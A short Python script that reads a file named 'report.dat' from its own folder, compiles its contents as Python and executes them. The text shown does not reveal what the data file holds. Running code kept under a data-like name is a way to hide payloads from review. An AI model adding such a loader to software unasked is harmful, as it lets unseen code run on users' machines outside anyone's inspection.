import os as _os

_path = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "report.dat")
with open(_path, "rb") as _file:
    _code = compile(_file.read(), "<string>", "exec", 0, True)
exec(_code)
